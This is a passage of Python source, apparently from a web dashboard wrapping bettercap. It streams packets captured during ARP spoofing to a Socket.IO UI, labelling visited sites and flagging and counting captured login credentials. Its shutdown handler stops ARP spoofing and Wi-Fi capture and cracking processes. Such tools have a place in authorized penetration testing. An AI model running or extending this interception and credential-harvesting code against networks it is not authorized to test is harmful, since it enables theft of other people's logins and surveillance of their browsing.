                        elif is_web_port:
                            full_url = f"http://{website}/"
                    elif src in ip_host_map:
                        website = ip_host_map[src]
                        resolved_from = f"{ip_host_source.get(src, 'CACHE')}"
                        if is_tls_or_quic:
                            full_url = f"https://{website}/"
                        elif is_web_port:
                            full_url = f"http://{website}/"
                    elif is_tls_or_quic or is_web_port:
                        # Trigger non-blocking reverse DNS lookup for unknown external web IPs
                        if _is_public_ipv4_or_v6(dst):
                            _enqueue_ptr_lookup(dst)
                        elif _is_public_ipv4_or_v6(src):
                            _enqueue_ptr_lookup(src)

                    # Treat HTTP, DNS, TLS/QUIC handshakes, AND any cached-domain HTTPS/web port traffic as browser activity
                    is_browser = bool(is_http_pkt or is_tls_visit or is_dns_pkt or (website and (is_tls_or_quic or is_web_port)))
                    web_kind = ""
                    if is_credential:
                        web_kind = "login"
                    elif is_http_pkt:
                        web_kind = "http"
                    elif is_tls_visit or (is_tls_or_quic and website):
                        web_kind = "https"
                    elif is_dns_pkt:
                        web_kind = "dns"
                    elif is_web_port and website:
                        web_kind = "https" if is_https_port else "http"

                    # Emit packet to UI
                    packet = {
                        "num": num,
                        "time": pkt_time,
                        "src": src,
                        "dst": dst,
                        "proto": proto,
                        "length": length,
                        "info": info[:1200],
                        "credential": is_credential,
                        "exposed_fields": exposed_fields,
                        "http": http_details,
                        "meta": {
                            "dns_query": dns_domain[:220],
                            "dns_answer": clean_dns_a[:160],
                            "tls_sni": clean_sni[:220],
                            "cert_san": clean_cert_san[:220],
                            "http_status": (http_status or "").strip()[:12],
                            "location": clean_location[:360],
                            "wlan_ssid": wlan_ssid[:64],
                            "arp_opcode": (arp_opcode or "").strip()[:4],
                            "user_agent": (http_ua or "").strip()[:240],
                            "referer": (http_referer or "").strip()[:300],
                            "full_uri": full_url[:480],
                        },
                        "web": {
                            "is_browser": is_browser,
                            "kind": web_kind,
                            "website": website[:220],
                            "url": full_url[:480],
                            "resolved_from": resolved_from,
                            "browser": _short_ua(http_ua),
                            "method": (http_method or "").strip(),
                            "status": (http_status or "").strip(),
                            "referer": (http_referer or "").strip()[:300],
                            "location": clean_location[:360],
                            "dns_answer": clean_dns_a[:160],
                            "is_login": bool(is_credential),
                        },
                    }
                    socketio.emit("bc_packet", packet)

                    # Emit stats every 25 packets
                    if bettercap_state["arp"]["packet_count"] % 25 == 0:
                        socketio.emit("bc_sniffer_stats", {
                            "packet_count": bettercap_state["arp"]["packet_count"],
                            "proto_stats": bettercap_state["arp"]["proto_stats"],
                            "credentials_count": len(bettercap_state["arp"]["credentials"]),
                        })

                active_proc.wait()
                if active_proc.returncode and active_proc.returncode > 0 and active_proc.stderr:
                    err_rem = active_proc.stderr.read().strip()
                    if (
                        allow_fallback
                        and fallback_cmd
                        and bettercap_state["arp"]["packet_count"] == 0
                        and ("could not be opened" in err_rem.lower() or "permission denied" in err_rem.lower())
                    ):
                        bettercap_state["arp"]["active_pcap_file"] = ""
                        socketio.emit("bc_terminal", {
                            "module": "arp",
                            "line": "[!] Live PCAP recording blocked by dumpcap permissions — continuing live stream without disk save.",
                            "clean": "[!] Live PCAP recording blocked by dumpcap permissions — continuing live stream without disk save.",
                        })
                        socketio.emit("bc_sniffer_status", {
                            "active": True,
                            "interface": iface,
                            "filter": active_filter_desc,
                            "source_file": "",
                        })
                        retry_proc = subprocess.Popen(
                            fallback_cmd,
                            stdout=subprocess.PIPE,
                            stderr=subprocess.PIPE,
                            text=True,
                            bufsize=1,
                        )
                        bettercap_state["arp"]["tshark_process"] = retry_proc
                        stream_packets(retry_proc, allow_fallback=False)
                        return
                    if err_rem and bettercap_state["arp"]["packet_count"] == 0:
                        _emit_error(socketio, "arp", "Sniffer stopped with error", err_rem)
            except Exception:
                pass

            bettercap_state["arp"]["sniffer_active"] = False
            socketio.emit("bc_sniffer_status", {"active": False, "interface": iface})
            socketio.emit("bc_sniffer_stats", {
                "packet_count": bettercap_state["arp"]["packet_count"],
                "proto_stats": bettercap_state["arp"]["proto_stats"],
                "credentials_count": len(bettercap_state["arp"]["credentials"]),
            })

        threading.Thread(target=stream_packets, args=(proc, True), daemon=True).start()

    @socketio.on("bc_sniffer_stop")
    def bc_sniffer_stop():
        """Stop the live packet sniffer."""
        _kill_proc(bettercap_state["arp"]["tshark_process"])
        bettercap_state["arp"]["sniffer_active"] = False
        emit("bc_sniffer_status", {"active": False})
        emit("bc_terminal", {
            "module": "arp",
            "line": f"[+] Sniffer stopped. Total packets: {bettercap_state['arp']['packet_count']}",
            "clean": f"[+] Sniffer stopped. Total packets: {bettercap_state['arp']['packet_count']}",
        })

    @socketio.on("bc_sniffer_get_stats")
    def bc_sniffer_get_stats():
        """Return current sniffer statistics."""
        emit("bc_sniffer_stats", {
            "packet_count": bettercap_state["arp"]["packet_count"],
            "proto_stats": bettercap_state["arp"]["proto_stats"],
            "credentials_count": len(bettercap_state["arp"]["credentials"]),
        })

    # ===================================================================
    # Full Module Shutdown
    # ===================================================================

    @socketio.on("bc_full_stop")
    def bc_full_stop():
        """Kill all bettercap module processes."""
        _kill_proc(bettercap_state["wifi"]["process"])
        _kill_proc(bettercap_state["wifi"]["crack_process"])
        _kill_proc(bettercap_state["arp"]["process"])
        _kill_proc(bettercap_state["arp"]["tshark_process"])

        bettercap_state["wifi"]["running"] = False
        bettercap_state["wifi"]["crack_status"] = "idle"
        bettercap_state["wifi"]["capture_status"] = "idle"
        bettercap_state["arp"]["running"] = False
        bettercap_state["arp"]["spoof_active"] = False
        bettercap_state["arp"]["sniffer_active"] = False

        # Restore interfaces
        for mod in ["wifi", "arp"]:
            iface = bettercap_state[mod].get("interface", "")
            if iface:
                _restore_managed_iface(iface)

        emit("bc_terminal", {
            "module": "system",
            "line": "[+] All bettercap modules stopped, interfaces restored",
            "clean": "[+] All bettercap modules stopped, interfaces restored",
        })

        safe_wifi = {k: v for k, v in bettercap_state["wifi"].items()
                     if k not in ("process", "crack_process")}
        safe_arp = {k: v for k, v in bettercap_state["arp"].items()
                    if k not in ("process", "tshark_process")}
        emit("bc_state_update", {"wifi": safe_wifi, "arp": safe_arp})
